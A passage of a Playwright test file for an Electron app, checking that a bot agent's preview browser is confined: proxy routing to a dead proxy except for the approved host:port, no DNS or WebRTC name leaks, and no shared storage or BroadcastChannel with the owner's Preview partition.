    expect(await resolveProxy('https://example.com/'), 'the agent partition stays on the dead proxy with no tab open').toBe(`PROXY ${PREVIEW_PROXY}`)
    expect(await resolveProxy('https://example.com/', 'preview-'), 'the owner Preview partition of the same Bot is untouched').toBe('DIRECT')

    // 5. What the net log says about names: nothing resolved a reserved name the page used while driven.
    await env.app.evaluate(({ netLog }) => netLog.stopLogging())
    const log = JSON.parse(readFileSync(netlog, 'utf8')) as { constants: { logEventTypes: Record<string, number> }; events: { type: number; params?: unknown }[] }
    const dnsTypes = new Set([log.constants.logEventTypes['HOST_RESOLVER_MANAGER_JOB'], log.constants.logEventTypes['DNS_TRANSACTION']])
    const looked = (n: string) => log.events.filter((e) => dnsTypes.has(e.type) && JSON.stringify(e.params ?? {}).includes(n)).length
    const err = stderr.join('')
    const p2p = (n: string) => err.includes(`Failed to resolve address for ${n}`)
    test.info().annotations.push({ type: 'name-resolution', description: JSON.stringify({ preview: looked(leaks.web), previewP2p: p2p(leaks.web), probeWindow: looked(leaks.probe), probeWindowP2p: p2p(leaks.probe), dnsPrefetchOnly: looked(leaks.dns) }) })
    expect(looked(leaks.web), 'no DNS lookup for the reserved name used in the preview (fetch, WebSocket, preconnect, WebTransport)').toBe(0)
    expect(p2p(leaks.web), 'and WebRTC resolved none (the page gave it only addresses)').toBe(false)
  } finally {
    b.stop()
    await env.app.evaluate(({ netLog }) => netLog.stopLogging()).catch(() => {})
    rmSync(join(netlog, '..'), { recursive: true, force: true })
  }
})

/** The same page and the same network probes, opened under each other spelling of the approved address: the key the owner approves is the exact host:port, and the dead proxy bypasses exactly that spelling. */
for (const spelling of ['localhost', '[::1]'] as const) {
  test(`key spelling ${spelling}: approved and opened as ${spelling}:<port>, the page, fetch and WebSocket work; an unapproved port gets zero connections`, async ({ page, env }) => {
    test.setTimeout(300_000)
    test.skip(spelling === '[::1]' && !dev6, 'this machine cannot bind ::1')
    const b = await bot(page, env)
    const p = spelling === '[::1]' ? port6 : port, host = `${spelling}:${p}`
    const leak = LEAK('spell')
    const resolveProxy = (u: string): Promise<string> => env.app.evaluate(({ session }, [id, url]) => session.fromPartition(`agentpreview:${id}`).resolveProxy(url as string), [b.id, u] as const)
    hits.length = 0; tcpIn = 0; udpIn.length = 0; proxied.length = 0
    try {
      put(env, { 'pv-spell': { match: 'pv spell', steps: [step({ action: 'preview_open', url: `http://${host}/net?leak=${leak}` })] } })
      await page.reload(); await page.locator('.rail').waitFor()
      await page.locator(`.rail [data-id="${b.id}"]`).first().click()
      await expect(page.getByRole('textbox', { name: 'Message' })).toBeVisible()
      const out = await b.run('pv spell')
      expect(out[0], `preview_open on ${host} opened the page: ${out[0]}`).toMatch(/^tabId t\d+\n/)
      const guest = (await guestOf(env, b.id, p))!
      expect(guest).toBeTruthy()
      await sleep(7000)
      expect(await urlOf(env, guest), 'the page is where it was opened').toContain(host)
      const r = JSON.parse(await inGuest<string>(env, guest, 'JSON.stringify(window.__r)')) as Record<string, string>
      test.info().annotations.push({ type: `results-${spelling}`, description: JSON.stringify(r) })
      expect(r['selfFetch'], `same-origin fetch on ${host}`).toBe('echo-ok')
      expect(r['selfXhr']).toBe('echo-ok')
      expect(r['selfWs'], `WebSocket on ${host}`).toBe('hi')
      for (const k of ['otherFetch', 'otherWs', 'leakFetch', 'leakWs']) expect(r[k], k).toMatch(/^ERR/)
      expect({ tcpIn, udpIn, hits }, 'the unapproved port saw nothing').toEqual({ tcpIn: 0, udpIn: [], hits: [] })
      expect(await resolveProxy(`http://${host}/`), 'the approved spelling is direct').toBe('DIRECT')
      expect(await resolveProxy(`http://127.0.0.1:${otherPort}/`), 'another port goes to the dead proxy').toBe(`PROXY ${PREVIEW_PROXY}`)
      expect(await resolveProxy(`http://${spelling === 'localhost' ? '127.0.0.1' : 'localhost'}:${p}/`), 'and the same port under another spelling').toBe(`PROXY ${PREVIEW_PROXY}`)
    } finally { b.stop() }
  })
}

test('own partition: an owner-opened Preview of the same origin does not share storage or BroadcastChannel with the agent preview', async ({ page, env }) => {
  test.setTimeout(300_000)
  const b = await bot(page, env)
  const base = `http://127.0.0.1:${port}`
  /** A window in the OWNER's partition for this Bot (preview-<id>, where Preview.tsx puts its webview), loaded on the fixture's origin. */
  const ownerWin = (): Promise<number> => env.app.evaluate(async ({ BrowserWindow, session }, [id, u]) => {
    const w = new BrowserWindow({ show: false, webPreferences: { session: session.fromPartition(`preview-${id}`), sandbox: true, contextIsolation: true } })
    await w.loadURL(u as string)
    return w.webContents.id
  }, [b.id, `${base}/blank`] as const)
  const kill = (id: number) => env.app.evaluate(({ BrowserWindow, webContents }, i) => { const w = BrowserWindow.fromWebContents(webContents.fromId(i as number)!); w?.destroy() }, id)
  const wins: number[] = []
  try {
    put(env, { 'pv-own': { match: 'pv own', steps: [step({ action: 'preview_open', url: `${base}/blank` })] } })
    await page.reload(); await page.locator('.rail').waitFor()
    await page.locator(`.rail [data-id="${b.id}"]`).first().click()
    await expect(page.getByRole('textbox', { name: 'Message' })).toBeVisible()
    await b.run('pv own')
    const guest = (await guestOf(env, b.id))!
    expect(guest, 'the agent preview is up').toBeTruthy()
    // Two owner Previews of the same Bot do share (the control: the channel and storage work in that partition).
    const [a1, a2] = [await ownerWin(), await ownerWin()]; wins.push(a1, a2)
    await inGuest(env, a1, `window.__got = []; const c = new BroadcastChannel('pv'); c.onmessage = (e) => window.__got.push(e.data); 1`)
    await inGuest(env, a2, `new BroadcastChannel('pv').postMessage('from-owner-2'); localStorage.setItem('own', '1'); 1`)
    await sleep(800)
    expect(JSON.parse(await inGuest<string>(env, a1, 'JSON.stringify(window.__got)')), 'control: two owner Previews share a channel').toEqual(['from-owner-2'])
    expect(await inGuest<string | null>(env, a1, `localStorage.getItem('own')`), 'and storage').toBe('1')
    // The agent's page speaks on the same channel name and writes the same origin's storage: the owner Preview hears and sees nothing.
    await inGuest(env, a1, `window.__got.length = 0; 1`)
    await inGuest(env, guest, `new BroadcastChannel('pv').postMessage('from-agent'); localStorage.setItem('k', 'agent-secret'); 1`)
    await sleep(800)
    expect(JSON.parse(await inGuest<string>(env, a1, 'JSON.stringify(window.__got)')), 'the owner Preview got nothing from the agent page').toEqual([])
    expect(await inGuest<string | null>(env, a1, `localStorage.getItem('k')`), 'and sees none of its storage').toBeNull()
    expect(await inGuest<string | null>(env, guest, `localStorage.getItem('own')`), 'nor the other way round').toBeNull()
  } finally { for (const w of wins) await kill(w).catch(() => {}); b.stop() }
})
